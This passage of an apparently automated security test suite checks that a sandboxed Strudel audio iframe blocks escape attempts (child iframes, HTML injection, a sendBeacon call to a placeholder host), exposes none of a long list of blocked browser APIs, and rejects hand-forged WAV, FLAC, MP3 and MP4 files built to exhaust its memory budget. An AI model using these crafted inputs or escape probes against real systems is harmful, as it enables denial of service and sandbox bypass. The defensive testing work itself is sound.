             constructor() { super(); this.port.postMessage({ phase: "UNVALIDATED-SECOND-FETCH" }); }
             process() { return false; }
           }
           registerProcessor("toctou-probe", ToctouEvil);`,
        );
      }
      return;
    }
    if (pathname === "/strudel/worklet-test/non-js.txt") {
      res.setHeader("Content-Type", "text/plain; charset=utf-8");
      res.end(`class NonJs extends AudioWorkletProcessor { process() { return false; } } registerProcessor("non-js", NonJs);`);
      return;
    }
    if (pathname === "/strudel/worklet-test/main.js") {
      workletCookieHeaders.push(req.headers.cookie ?? "");
      res.setHeader("Content-Type", "text/javascript; charset=utf-8");
      res.end(
        `import { depInfo } from "./helper.js";
         class RelProbe extends AudioWorkletProcessor {
           constructor() {
             super();
             this.port.postMessage({
               mainUrl: import.meta.url,
               depInfo,
               mainWasm: typeof globalThis.WebAssembly,
               mainSab: typeof globalThis.SharedArrayBuffer,
             });
           }
           process() { return false; }
         }
         registerProcessor("rel-probe", RelProbe);`,
      );
      return;
    }
    if (pathname === "/strudel/worklet-test/helper.js") {
      workletCookieHeaders.push(req.headers.cookie ?? "");
      res.setHeader("Content-Type", "text/javascript");
      res.end(
        `export const depInfo = { helperUrl: import.meta.url, wasm: typeof globalThis.WebAssembly, sab: typeof globalThis.SharedArrayBuffer };`,
      );
      return;
    }
    const p = resolve("dist", pathname.replace(/^\/+/, ""));
    if (!existsSync(p)) {
      res.statusCode = 404;
      res.end();
      return;
    }
    res.setHeader("Content-Type", mime[extname(p)] ?? "application/octet-stream");
    res.setHeader("Content-Security-Policy", csp);
    res.end(readFileSync(p));
  });
  await new Promise<void>((ok) => assetSrv.listen(0, "127.0.0.1", ok));
  const port = (assetSrv.address() as { port: number }).port;
  const dir = mkdtempSync(join(tmpdir(), "omnisynth-strudel-sec-"));
  const parentHtml = join(dir, "parent.html");
  writeFileSync(
    parentHtml,
    `<!doctype html><html><body><script>window.__strudelReady = new Promise((r) => { const onMsg = (e) => { if (e.data?.channel === "omnisynth-strudel" && e.data?.type === "ready") { window.removeEventListener("message", onMsg); r(true); } }; window.addEventListener("message", onMsg); });</script><iframe id="f" sandbox="allow-scripts allow-same-origin" allow="autoplay" src="http://127.0.0.1:${port}/strudel/index.html"></iframe></body></html>`,
  );
  const browser = await chromium.launch({
    headless: true,
    args: ["--autoplay-policy=no-user-gesture-required", "--force-webrtc-ip-handling-policy=disable_non_proxied_udp"],
  });
  try {
    const page = await browser.newPage();
    const pageErrors: string[] = [];
    page.on("pageerror", (err) => pageErrors.push(err.message));
    // Set an origin cookie BEFORE loading the sandbox so we can verify WorkletOptions.credentials: "omit".
    await page.goto(`http://127.0.0.1:${port}/set-cookie`);
    await page.goto(`file://${parentHtml}`);
    let nextStrudelOp = 0;
    const sendStrudel = (action: "evaluate" | "stop", code?: string) => {
      const id = ++nextStrudelOp;
      return page.evaluate(
        async ([reqId, act, src]) => {
          await Promise.race([
            (window as unknown as { __strudelReady: Promise<boolean> }).__strudelReady,
            new Promise((_r, rej) => setTimeout(() => rej(new Error("strudel ready timeout")), 15000)),
          ]);
          const frameWin = (document.getElementById("f") as HTMLIFrameElement).contentWindow!;
          return new Promise<{ ok: boolean; error?: string; state?: { playing: boolean; error: string | null; events: number } }>((resolveRes) => {
            const timer = setTimeout(() => resolveRes({ ok: false, error: "timeout" }), 15000);
            const onMsg = (e: MessageEvent) => {
              if (e.data?.channel === "omnisynth-strudel" && e.data?.type === "reply" && e.data?.id === reqId) {
                clearTimeout(timer);
                window.removeEventListener("message", onMsg);
                resolveRes(e.data as { ok: boolean; error?: string; state?: { playing: boolean; error: string | null; events: number } });
              }
            };
            window.addEventListener("message", onMsg);
            frameWin.postMessage({ channel: "omnisynth-strudel", id: reqId, operation: reqId, action: act, code: src }, "*");
          });
        },
        [id, action, code] as const,
      );
    };
    const evalStrudel = (_id: number, code: string) => sendStrudel("evaluate", code);
    const stopStrudel = () => sendStrudel("stop");

    // 1. Child-iframe escape, HTML injection, DOMParser, WebRTC/Worker, oversized & cumulative
    // Web Audio allocations, GC budget release, and pre-decode decodeAudioData bounds.
    const r1 = await evalStrudel(
      1,
      `
      if (typeof RTCPeerConnection !== 'undefined' || typeof Worker !== 'undefined' || typeof DOMParser !== 'undefined' || typeof XSLTProcessor !== 'undefined' || typeof WebAssembly !== 'undefined' || typeof initStrudel !== 'undefined') throw new Error('GLOBALS_NOT_DISABLED');
      for (const k of ['AudioData','VideoFrame','ImageDecoder','AudioDecoder','VideoDecoder','AudioEncoder','VideoEncoder','EncodedAudioChunk','EncodedVideoChunk','MediaRecorder','MediaSource','ManagedMediaSource','indexedDB','caches','localStorage','sessionStorage','BroadcastChannel','Notification','PaymentRequest','WebSocketStream','WebTransport','EventSource','cookieStore','webkitRequestFileSystem','webkitResolveLocalFileSystemURL','FileSystemWritableFileStream','navigation','speechSynthesis','SpeechSynthesisUtterance','MediaStream','MediaStreamTrack','RTCDataChannel','EyeDropper','Serial','USB','HID','Bluetooth','BarcodeDetector']) {
        if (typeof globalThis[k] !== 'undefined') throw new Error('STRUDEL_BLOCKED_GLOBAL_PRESENT:' + k);
      }
      for (const p of ['gpu','storage','locks','clipboard','mediaDevices','bluetooth','usb','hid','serial','credentials','wakeLock','geolocation','vibrate','share','canShare','getBattery','keyboard','presentation','managed','xr']) {
        if (navigator[p] !== undefined) throw new Error('STRUDEL_NAV_PROP_PRESENT:' + p);
      }
      if (navigator.sendBeacon('https://example.com', 'x') !== false) throw new Error('STRUDEL_SENDBEACON_NOT_FALSE');
      let midiBlocked = false;
      try { navigator.requestMIDIAccess(); } catch { midiBlocked = true; }
      if (!midiBlocked) throw new Error('STRUDEL_MIDI_NOT_BLOCKED');
      if (alert('x') !== undefined || confirm('x') !== false || prompt('x') !== null || print() !== undefined) throw new Error('STRUDEL_MODALS_NOT_NOOP');
      if (document.cookie !== '') throw new Error('STRUDEL_COOKIE_GET_NOT_EMPTY');
      let cookieSetBlocked = false;
      try { document.cookie = 'a=1'; } catch { cookieSetBlocked = true; }
      if (!cookieSetBlocked) throw new Error('STRUDEL_COOKIE_SET_NOT_BLOCKED');
      if (navigator.serviceWorker !== undefined) throw new Error('STRUDEL_SW_PRESENT');
      if (typeof ServiceWorkerContainer !== 'undefined') {
        let swRegBlocked = false;
        try { ServiceWorkerContainer.prototype.register.call({}, '/sw.js'); } catch { swRegBlocked = true; }
        if (!swRegBlocked) throw new Error('STRUDEL_SW_REG_NOT_BLOCKED');
      }
      if (window.open('about:blank') !== null) throw new Error('WINDOW_OPEN_NOT_NULL');
      let iframeBlocked = false;
      try { document.createElement('iframe'); } catch { iframeBlocked = true; }
      if (!iframeBlocked) throw new Error('IFRAME_NOT_BLOCKED');
      let iframeNsBlocked = false;
      try { document.createElementNS('http://www.w3.org/1999/xhtml', 'IFRAME'); } catch { iframeNsBlocked = true; }
      if (!iframeNsBlocked) throw new Error('IFRAMENS_NOT_BLOCKED');
      let domImplBlocked = false;
      try { document.implementation.createDocument('http://www.w3.org/1999/xhtml', 'iframe', null); } catch { domImplBlocked = true; }
      if (!domImplBlocked) throw new Error('DOMIMPL_IFRAME_NOT_BLOCKED');
      if (typeof XMLHttpRequest !== 'undefined') throw new Error('STRUDEL_XHR_EXPOSED');
      if (Object.isExtensible(parent.postMessage)) throw new Error('STRUDEL_PARENT_POSTMESSAGE_EXTENSIBLE');
      if (Object.isExtensible(Object.getOwnPropertyDescriptor(parent.location, 'href').set)) throw new Error('STRUDEL_PARENT_LOC_HREF_EXTENSIBLE');
      let htmlBlocked = false;
      try { document.body.innerHTML = '<iframe></iframe>'; } catch { htmlBlocked = true; }
      if (!htmlBlocked) throw new Error('INNERHTML_NOT_BLOCKED');
      for (const g of ['webkitMediaStream','MediaStreamTrackProcessor','MediaStreamTrackGenerator','FencedFrameConfig','Fence','fence','Sanitizer']) {
        if (typeof globalThis[g] !== 'undefined') throw new Error('STRUDEL_P21_GLOBAL_PRESENT:' + g);
      }
      let strudelExecCmdBlocked = false;
      try { document.execCommand('insertHTML', false, '<iframe></iframe>'); } catch { strudelExecCmdBlocked = true; }
      if (!strudelExecCmdBlocked || window.length !== 0 || document.querySelectorAll('iframe').length !== 0) throw new Error('STRUDEL_EXECCOMMAND_NOT_BLOCKED');
      const sp21Div = document.createElement('div');
      for (const m of ['setHTML','setHTMLUnsafe','appendHTML','appendHTMLUnsafe','streamAppendHTML','streamAppendHTMLUnsafe']) {
        if (typeof sp21Div[m] === 'function') {
          let mb = false;
          try { sp21Div[m]('<iframe></iframe>'); } catch { mb = true; }
          if (!mb) throw new Error('STRUDEL_HTML_METHOD_NOT_BLOCKED:' + m);
        }
      }
      if (window.length !== 0 || document.querySelectorAll('iframe').length !== 0) throw new Error('STRUDEL_CHILD_FRAME_LEAKED');
      // 2D graphics surface caps and WebGL GPU caps must also apply in Strudel.
      const sc = document.createElement('canvas');
      sc.width = 65535;
      sc.height = 65535;
      if (sc.width > 4096 || sc.height > 4096) throw new Error('STRUDEL_CANVAS_UNCAPPED');
      const sgl = sc.getContext('webgl2') || sc.getContext('webgl');
      if (sgl) {
        const stex = sgl.createTexture();
        sgl.bindTexture(sgl.TEXTURE_2D, stex);
        let sglBlocked = false;
        try { sgl.texImage2D(sgl.TEXTURE_2D, 0, sgl.RGBA, 8192, 8192, 0, sgl.RGBA, sgl.UNSIGNED_BYTE, null); } catch { sglBlocked = true; }
        if (!sglBlocked) throw new Error('STRUDEL_WEBGL_NOT_BLOCKED');
        sgl.deleteTexture(stex);
      }
      sc.width = 1;
      sc.height = 1;
      // OffscreenCanvas.transferToImageBitmap must be budgeted and release accounting on ImageBitmap.close().
      const toc = new OffscreenCanvas(4096, 4096);
      toc.getContext('2d');
      const keepBms = [];
      let transferCumBlocked = false;
      try {
        for (let i = 0; i < 15; i++) keepBms.push(toc.transferToImageBitmap());
      } catch {
        transferCumBlocked = true;
      }
      if (!transferCumBlocked || keepBms.length === 0) throw new Error('STRUDEL_TRANSFER_BITMAP_NOT_BUDGETED');
      for (const bm of keepBms) bm.close();
      keepBms.length = 0;
      const afterCloseBm = toc.transferToImageBitmap();
      if (afterCloseBm.width !== 4096 || afterCloseBm.height !== 4096) throw new Error('STRUDEL_TRANSFER_AFTER_CLOSE_BROKEN');
      afterCloseBm.close();
      toc.width = 1;
      toc.height = 1;
      const keepImgs = [];
      let gfxCumBlocked = false;
      try {
        for (let i = 0; i < 20; i++) keepImgs.push(new ImageData(4096, 4096));
      } catch {
        gfxCumBlocked = true;
      }
      if (!gfxCumBlocked || keepImgs.length === 0) throw new Error('STRUDEL_GFX_CUMULATIVE_NOT_BLOCKED');
      keepImgs.length = 0;
      let oacBlocked = false;
      try { new OfflineAudioContext(16, 16 * 1024 * 1024, 44100); } catch { oacBlocked = true; }
      if (!oacBlocked) throw new Error('OAC_POS_NOT_BLOCKED');
      let oacNegBlocked = false;
      try { new OfflineAudioContext(1, -1, 44100); } catch { oacNegBlocked = true; }
      if (!oacNegBlocked) throw new Error('OAC_NEG_NOT_BLOCKED');
      let oacOptsBlocked = false;
      try { new OfflineAudioContext({ numberOfChannels: 16, length: 16 * 1024 * 1024, sampleRate: 44100 }); } catch { oacOptsBlocked = true; }
      if (!oacOptsBlocked) throw new Error('OAC_OPTS_NOT_BLOCKED');
      if (typeof globalThis.getAudioContext !== 'undefined') throw new Error('GET_AUDIO_CONTEXT_EXPOSED');
      if (typeof globalThis.getSuperdoughAudioController !== 'undefined') throw new Error('GET_SUPERDOUGH_CTRL_EXPOSED');
      const liveAc = new AudioContext();
      try {
        let bufBlocked = false;
        try { liveAc.createBuffer(16, 16 * 1024 * 1024, 44100); } catch { bufBlocked = true; }
        if (!bufBlocked) throw new Error('CREATEBUFFER_NOT_BLOCKED');
        let bufNegBlocked = false;
        try { liveAc.createBuffer(1, -1, 44100); } catch { bufNegBlocked = true; }
        if (!bufNegBlocked) throw new Error('CREATEBUFFER_NEG_NOT_BLOCKED');
        let abBlocked = false;
        try { new AudioBuffer({ numberOfChannels: 16, length: 16 * 1024 * 1024, sampleRate: 44100 }); } catch { abBlocked = true; }
        if (!abBlocked) throw new Error('AUDIOBUFFER_NOT_BLOCKED');
        let delayBigBlocked = false;
        try { liveAc.createDelay(179.99); } catch { delayBigBlocked = true; }
        if (!delayBigBlocked) throw new Error('CREATEDELAY_179_NOT_BLOCKED');
        let delayNodeBigBlocked = false;
        try { new DelayNode(liveAc, { maxDelayTime: 179.99, channelCount: 32, channelCountMode: 'explicit' }); } catch { delayNodeBigBlocked = true; }
        if (!delayNodeBigBlocked) throw new Error('DELAYNODE_179_NOT_BLOCKED');
        let pwBigBlocked = false;
        try { liveAc.createPeriodicWave(new Float32Array(262144), new Float32Array(262144)); } catch { pwBigBlocked = true; }
        if (!pwBigBlocked) throw new Error('PERIODICWAVE_GIANT_NOT_BLOCKED');
        const ws = liveAc.createWaveShaper();
        let wsBigBlocked = false;
        try { ws.curve = new Float32Array(500000); } catch { wsBigBlocked = true; }
        if (!wsBigBlocked) throw new Error('WAVESHAPER_GIANT_NOT_BLOCKED');
        ws.curve = new Float32Array(4096);
        ws.curve = null;
      } finally {
        void liveAc.close().catch(() => {});
      }
      // Overlapping look-ahead re-queries of the same cycle-0 onset must not falsely hush.
      const base = stack(s("sbd*4").crush(4), s("white*4").room(0.2).delay(0.25));
      base
      `,
    );
    assert.equal(r1.ok, true, r1.error ?? "");
    const strudelFrame = page.frames().find((f) => f !== page.mainFrame());
    assert.ok(strudelFrame, "strudel iframe present");
    // Wait for r1's cycle-0 `.room(0.2)` reverb ConvolverNode IR OfflineAudioContext to finish
    // assigning `convolver.buffer`, then stop playback before intentionally exhausting the 32M
    // audio sample budget below (otherwise `reverbGen.oncomplete` can race and throw an uncaught
    // pageerror on slower CI runners). Because `getSuperdoughAudioController` is intentionally
    // locked down as undefined inside the Strudel frame, give the short cycle-0 reverb IR time
    // to settle before calling hush().
    await strudelFrame!.evaluate(async () => {
      await new Promise((r) => setTimeout(r, 400));
    });
    const r1Stop = await stopStrudel();
    assert.equal(r1Stop.ok, true, r1Stop.error ?? "");
    // Verify post-stop lockdown: timers and new AudioContext/OfflineAudioContext are blocked while stopped.
    const postStopLocked = await strudelFrame!.evaluate(() => {
      let timerBlocked = false;
      let oacBlocked = false;
      try { setTimeout(() => {}, 10); } catch { timerBlocked = true; }
      try { new OfflineAudioContext(1, 128, 44100); } catch { oacBlocked = true; }
      return { timerBlocked, oacBlocked };
    });
    assert.deepEqual(postStopLocked, { timerBlocked: true, oacBlocked: true }, "stopped Strudel frame must block timers and new AudioContexts");
    // Activate a clean silent evaluation before exercising the live sample budget inside the frame.
    const rSilence = await evalStrudel(2, "silence");
    assert.equal(rSilence.ok, true, rSilence.error ?? "");
    // Drain any in-flight superdough microtask/callback triggered just before hush().
    await new Promise((r) => setTimeout(r, 50));

    // 1b. Verify cumulative live sample budget, rollback on native failure, GC release, and pre-decode decodeAudioData bounds inside the Strudel frame.
    // Strudel runs cross-origin (OOPIF), so attach CDP to the iframe target itself to trigger V8 GC in its isolate.
    const cdp = await page.context().newCDPSession(strudelFrame!);
    const budgetCheck1 = await strudelFrame!.evaluate(async () => {
      const ac = new OfflineAudioContext(1, 128, 44100);
      // Failed native allocation (invalid sampleRate 0) must roll back without consuming budget.
      let failedNativeThrew = false;
      try {
        ac.createBuffer(1, 20_000_000, 0);
      } catch {
        failedNativeThrew = true;
      }
      // Retain two individually permitted 14M-sample buffers (28M live on top of r1's active reverb/delay);
      // a third 5M allocation must throw.
      const retained: AudioBuffer[] = [
        ac.createBuffer(1, 14_000_000, 44100),
        new AudioBuffer({ numberOfChannels: 1, length: 14_000_000, sampleRate: 44100 }),
      ];
      (globalThis as Record<string, unknown>).__testRetainedAudio = retained;
      let cumulativeBlocked = false;
      try {
        ac.createBuffer(1, 5_000_000, 44100);
      } catch {
        cumulativeBlocked = true;
      }
      // Crafted 44-byte WAV claiming 64M samples must be rejected pre-decode.
      const bigWav = new ArrayBuffer(44);
      const dv = new DataView(bigWav);
      [0x52, 0x49, 0x46, 0x46].forEach((b, i) => dv.setUint8(i, b));
      dv.setUint32(4, 36 + 128_000_000, true);
      [0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20].forEach((b, i) => dv.setUint8(8 + i, b));
      dv.setUint32(16, 16, true);
      dv.setUint16(20, 1, true);
      dv.setUint16(22, 1, true);
      dv.setUint32(24, 44100, true);
      dv.setUint32(28, 88200, true);
      dv.setUint16(32, 2, true);
      dv.setUint16(34, 16, true);
      [0x64, 0x61, 0x74, 0x61].forEach((b, i) => dv.setUint8(36 + i, b));
      dv.setUint32(40, 128_000_000, true);
      let decodeWavBlocked = false;
      try {
        await ac.decodeAudioData(bigWav);
      } catch {
        decodeWavBlocked = true;
      }
      // Crafted FLAC header claiming 64M samples must be rejected pre-decode.
      const bigFlac = new Uint8Array(42);
      bigFlac.set([0x66, 0x4c, 0x61, 0x43, 0x80, 0x00, 0x00, 0x22], 0);
      // STREAMINFO: sr=44100 (0x0ac44), ch=2 (1), bps=16 (15), totalSamples=32_000_001 -> 64_000_002 samples
      bigFlac[18] = 0x0a;
      bigFlac[19] = 0xc4;
      bigFlac[20] = 0x42; // low nibble sr=4, ch-1=1 -> 0b0100_001_0
      bigFlac[21] = 0xf0; // bps=15, top 4 bits totalSamples=0
      new DataView(bigFlac.buffer).setUint32(22, 32_000_001, false);
      let decodeFlacBlocked = false;
      try {
        await ac.decodeAudioData(bigFlac.buffer);
      } catch {
        decodeFlacBlocked = true;
      }
      // Valid small 128-sample PCM WAV must still decode cleanly (128 samples fits remaining 2M budget).
      const smallWav = new ArrayBuffer(44 + 256);
      const sdv = new DataView(smallWav);
      [0x52, 0x49, 0x46, 0x46].forEach((b, i) => sdv.setUint8(i, b));
      sdv.setUint32(4, 36 + 256, true);
      [0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20].forEach((b, i) => sdv.setUint8(8 + i, b));
      sdv.setUint32(16, 16, true);
      sdv.setUint16(20, 1, true);
      sdv.setUint16(22, 1, true);
      sdv.setUint32(24, 44100, true);
      sdv.setUint32(28, 88200, true);
      sdv.setUint16(32, 2, true);
      sdv.setUint16(34, 16, true);
      [0x64, 0x61, 0x74, 0x61].forEach((b, i) => sdv.setUint8(36 + i, b));
      sdv.setUint32(40, 256, true);
      const decodedSmall = await ac.decodeAudioData(smallWav);
      const smallDecodedLen = decodedSmall.length;
      // WAV with 2,047 leading JUNK chunks before data must be rejected pre-decode.
      const junkCount = 2047;
      const junkDataLen = 100_000;
      const junkWav = new Uint8Array(12 + 24 + junkCount * 8 + 8 + junkDataLen);
      const jdv = new DataView(junkWav.buffer);
      junkWav.set([0x52, 0x49, 0x46, 0x46], 0);
      jdv.setUint32(4, junkWav.length - 8, true);
      junkWav.set([0x57, 0x41, 0x56, 0x45], 8);
      let jp = 12;
      junkWav.set([0x66, 0x6d, 0x74, 0x20], jp);
      jdv.setUint32(jp + 4, 16, true);
      jdv.setUint16(jp + 8, 1, true);
      jdv.setUint16(jp + 10, 1, true);
      jdv.setUint32(jp + 12, 8000, true);
      jdv.setUint32(jp + 16, 8000, true);
      jdv.setUint16(jp + 20, 1, true);
      jdv.setUint16(jp + 22, 8, true);
      jp += 24;
      for (let i = 0; i < junkCount; i++) {
        junkWav.set([0x4a, 0x55, 0x4e, 0x4b], jp);
        jdv.setUint32(jp + 4, 0, true);
        jp += 8;
      }
      junkWav.set([0x64, 0x61, 0x74, 0x61], jp);
      jdv.setUint32(jp + 4, junkDataLen, true);
      let decodeJunkWavBlocked = false;
      try {
        await ac.decodeAudioData(junkWav.buffer);
      } catch {
        decodeJunkWavBlocked = true;
      }
      // WAV with forged blockAlign=65535 (1 MiB 8-bit 8kHz mono -> ~5.5M samples @ 44.1kHz) must exceed remaining ~4M budget.
      const forgedAlignData = 1_000_000;
      const forgedAlignWav = new Uint8Array(44 + forgedAlignData);
      const fdv = new DataView(forgedAlignWav.buffer);
      forgedAlignWav.set([0x52, 0x49, 0x46, 0x46], 0);
      fdv.setUint32(4, 36 + forgedAlignData, true);
      forgedAlignWav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      fdv.setUint32(16, 16, true);
      fdv.setUint16(20, 1, true);
      fdv.setUint16(22, 1, true);
      fdv.setUint32(24, 8000, true);
      fdv.setUint32(28, 8000, true);
      fdv.setUint16(32, 65535, true);
      fdv.setUint16(34, 8, true);
      forgedAlignWav.set([0x64, 0x61, 0x74, 0x61], 36);
      fdv.setUint32(40, forgedAlignData, true);
      let decodeForgedAlignBlocked = false;
      try {
        await ac.decodeAudioData(forgedAlignWav.buffer);
      } catch {
        decodeForgedAlignBlocked = true;
      }
      // MP3 with mid-stream "APETAGEX" followed by 4,500 frames (~5.18M samples) must exceed remaining ~4M budget.
      const mp3Frame = new Uint8Array(104);
      mp3Frame.set([0xff, 0xfb, 0x10, 0xc0], 0);
      const apeMp3 = new Uint8Array(104 + 8 + 4500 * 104);
      apeMp3.set(mp3Frame, 0);
      apeMp3.set([0x41, 0x50, 0x45, 0x54, 0x41, 0x47, 0x45, 0x58], 104);
      for (let i = 0; i < 4500; i++) apeMp3.set(mp3Frame, 112 + i * 104);
      let decodeApeMp3Blocked = false;
      try {
        await ac.decodeAudioData(apeMp3.buffer);
      } catch (err) {
        decodeApeMp3Blocked = /budget|exceeds/i.test(String(err));
      }
      // Forged MP4 (1e9 timescale, stts delta=1, stsd ch=1, esds 5.1 ch=6, 1000 packets -> ~6.1M samples) must fail pre-decode budget.
      const mkBox = (tag: string, ...parts: Uint8Array[]): Uint8Array => {
        const len = 8 + parts.reduce((a, p) => a + p.length, 0);
        const out = new Uint8Array(len);
        new DataView(out.buffer).setUint32(0, len, false);
        for (let i = 0; i < 4; i++) out[4 + i] = tag.charCodeAt(i);
        let off = 8;
        for (const p of parts) {
          out.set(p, off);
          off += p.length;
        }
        return out;
      };
      const ftyp = mkBox("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 2, 0, 0x69, 0x73, 0x6f, 0x6d]));
      const mvhdB = new Uint8Array(20);
      new DataView(mvhdB.buffer).setUint32(12, 1_000_000_000, false);
      new DataView(mvhdB.buffer).setUint32(16, 1, false);
      const mdhdB = new Uint8Array(20);
      new DataView(mdhdB.buffer).setUint32(12, 1_000_000_000, false);
      new DataView(mdhdB.buffer).setUint32(16, 1, false);
      const hdlrB = new Uint8Array(16);
      hdlrB.set([0x73, 0x6f, 0x75, 0x6e], 8);
      const decSpec = new Uint8Array([0x05, 0x02, 0x12, 0x30]); // AAC-LC, 44.1kHz, 6ch
      const decCfg = new Uint8Array([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...decSpec]);
      const esDescr = new Uint8Array([0x03, 3 + decCfg.length, 0, 1, 0, ...decCfg]);
      const esdsBox = mkBox("esds", new Uint8Array(4), esDescr);
      const entHdr = new Uint8Array(28);
      new DataView(entHdr.buffer).setUint16(16, 1, false); // forged ch=1
      new DataView(entHdr.buffer).setUint16(18, 16, false);
      new DataView(entHdr.buffer).setUint16(24, 44100, false);
      const stsdHdr = new Uint8Array(8);
      new DataView(stsdHdr.buffer).setUint32(4, 1, false);
      const stsdBox = mkBox("stsd", stsdHdr, mkBox("mp4a", entHdr, esdsBox));
      const sttsB = new Uint8Array(16);
      new DataView(sttsB.buffer).setUint32(4, 1, false);
      new DataView(sttsB.buffer).setUint32(8, 1000, false);
      new DataView(sttsB.buffer).setUint32(12, 1, false);
      const stszB = new Uint8Array(12);
      new DataView(stszB.buffer).setUint32(8, 1000, false);
      const moov = mkBox("moov", mkBox("mvhd", mvhdB), mkBox("trak", mkBox("mdia", mkBox("mdhd", mdhdB), mkBox("hdlr", hdlrB), mkBox("minf", mkBox("stbl", stsdBox, mkBox("stts", sttsB), mkBox("stsz", stszB))))));
      const forgedMp4 = new Uint8Array(ftyp.length + moov.length);
      forgedMp4.set(ftyp, 0);
      forgedMp4.set(moov, ftyp.length);
      let decodeForgedMp4Blocked = false;
      try {
        await ac.decodeAudioData(forgedMp4.buffer);
      } catch (err) {
        decodeForgedMp4Blocked = /budget|exceeds/i.test(String(err));
      }
      // Streaming WAV (`data.size = 0` with 1 MiB 8-bit 8kHz mono payload -> ~5.5M samples @ 44.1kHz) must exceed remaining ~4M budget.
      const streamWav = new Uint8Array(44 + 1_000_000);
      const swdv = new DataView(streamWav.buffer);
      streamWav.set([0x52, 0x49, 0x46, 0x46], 0);
      swdv.setUint32(4, 36, true);
      streamWav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      swdv.setUint32(16, 16, true);
      swdv.setUint16(20, 1, true);
      swdv.setUint16(22, 1, true);
      swdv.setUint32(24, 8000, true);
      swdv.setUint32(28, 8000, true);
      swdv.setUint16(32, 1, true);
      swdv.setUint16(34, 8, true);
      streamWav.set([0x64, 0x61, 0x74, 0x61], 36);
      swdv.setUint32(40, 0, true);
      let decodeStreamingWavBlocked = false;
      try {
        await ac.decodeAudioData(streamWav.buffer);
      } catch (err) {
        decodeStreamingWavBlocked = /budget|exceeds/i.test(String(err));
      }
      // WAVE_FORMAT_EXTENSIBLE (0xfffe) SubFormat MP3 (0x0055) with forged fmt.sr=48000, bps=64 hiding 1000 8kHz stereo MP3 frames (~6.35M samples @ 44.1kHz).
      const extMp3Frames = 1000;
      const extMp3Wav = new Uint8Array(68 + extMp3Frames * 72);
      const edv = new DataView(extMp3Wav.buffer);
      extMp3Wav.set([0x52, 0x49, 0x46, 0x46], 0);
      edv.setUint32(4, extMp3Wav.length - 8, true);
      extMp3Wav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      edv.setUint32(16, 40, true);
      edv.setUint16(20, 0xfffe, true);
      edv.setUint16(22, 1, true);
      edv.setUint32(24, 48000, true);
      edv.setUint32(28, 2000, true);
      edv.setUint16(32, 8, true);
      edv.setUint16(34, 64, true);
      edv.setUint16(36, 22, true);
      edv.setUint16(38, 64, true);
      edv.setUint32(40, 4, true);
      edv.setUint32(44, 0x00000055, true);
      edv.setUint16(48, 0x0000, true);
      edv.setUint16(50, 0x0010, true);
      extMp3Wav.set([0x80, 0x00, 0x00, 0xaa, 0x00, 0x38, 0x9b, 0x71], 52);
      extMp3Wav.set([0x64, 0x61, 0x74, 0x61], 60);
      edv.setUint32(64, extMp3Frames * 72, true);
      for (let i = 0; i < extMp3Frames; i++) extMp3Wav.set([0xff, 0xe3, 0x18, 0x00], 68 + i * 72);
      let decodeExtMp3WavBlocked = false;
      try {
        await ac.decodeAudioData(extMp3Wav.buffer);
      } catch (err) {
        decodeExtMp3WavBlocked = /budget|exceeds/i.test(String(err));
      }
      // createScriptProcessor must coerce bufferSize once and enforce cumulative 32M budget (reclaimed on GC below).
      let spToctouCalls = 0;
      const spToctouNode = ac.createScriptProcessor(
        { valueOf() { return ++spToctouCalls === 1 ? 256 : 16384; } } as unknown as number,
        1,
        1,
      );
      const spToctouSafe = spToctouCalls === 1 && spToctouNode.bufferSize === 256;
      const spNodes: ScriptProcessorNode[] = [];
      let spCumBlocked = false;
      try {
        for (let i = 0; i < 16; i++) spNodes.push(ac.createScriptProcessor(4096, 32, 32));
      } catch {
        spCumBlocked = true;
      }
      const spCreatedCount = spNodes.length;
      // Release retained buffers so GC can reclaim their reservation.
      delete (globalThis as Record<string, unknown>).__testRetainedAudio;
      return {
        failedNativeThrew,
        cumulativeBlocked,
        decodeWavBlocked,
        decodeFlacBlocked,
        smallDecodedLen,
        decodeJunkWavBlocked,
        decodeForgedAlignBlocked,
        decodeApeMp3Blocked,
        decodeForgedMp4Blocked,
        decodeStreamingWavBlocked,
        decodeExtMp3WavBlocked,
        spToctouSafe,
        spCumBlocked,
        spCreatedCount,
      };
    });
    assert.equal(budgetCheck1.failedNativeThrew, true);
    assert.equal(budgetCheck1.cumulativeBlocked, true, "retained buffers hitting 32M cumulative budget must block further allocations");
    assert.equal(budgetCheck1.decodeWavBlocked, true, "oversized WAV must be rejected before native decodeAudioData");
    assert.equal(budgetCheck1.decodeFlacBlocked, true, "oversized FLAC must be rejected before native decodeAudioData");
    assert.equal(budgetCheck1.smallDecodedLen, 128, "valid small WAV must decode cleanly");
    assert.equal(budgetCheck1.decodeJunkWavBlocked, true, "WAV with >2048 chunks must be rejected before native decodeAudioData");
    assert.equal(budgetCheck1.decodeForgedAlignBlocked, true, "WAV with forged blockAlign must not bypass cumulative sample budget");
    assert.equal(budgetCheck1.decodeApeMp3Blocked, true, "MP3 with mid-stream APETAGEX must not bypass cumulative sample budget");
    assert.equal(budgetCheck1.decodeForgedMp4Blocked, true, "MP4 with forged timescale/stts/stsd must not bypass cumulative sample budget");
    assert.equal(budgetCheck1.decodeStreamingWavBlocked, true, "streaming WAV data.size=0 must not bypass cumulative sample budget");
    assert.equal(budgetCheck1.decodeExtMp3WavBlocked, true, "WAVE_FORMAT_EXTENSIBLE MP3-in-WAV must not bypass cumulative sample budget");
    assert.equal(budgetCheck1.spToctouSafe, true, "createScriptProcessor must coerce bufferSize once");
    assert.equal(budgetCheck1.spCumBlocked, true, "repeated createScriptProcessor allocations must hit cumulative 32M budget");
    assert.ok(budgetCheck1.spCreatedCount > 0 && budgetCheck1.spCreatedCount < 16, `unexpected ScriptProcessor count: ${budgetCheck1.spCreatedCount}`);

    // Force V8 GC and verify discarded 30M-sample buffers release budget so another 20M allocation succeeds (50M lifetime total > 32M).
    let gcReleased = false;
    for (let attempt = 0; attempt < 6 && !gcReleased; attempt++) {
      await cdp.send("HeapProfiler.collectGarbage");
      await new Promise((r) => setTimeout(r, 50));
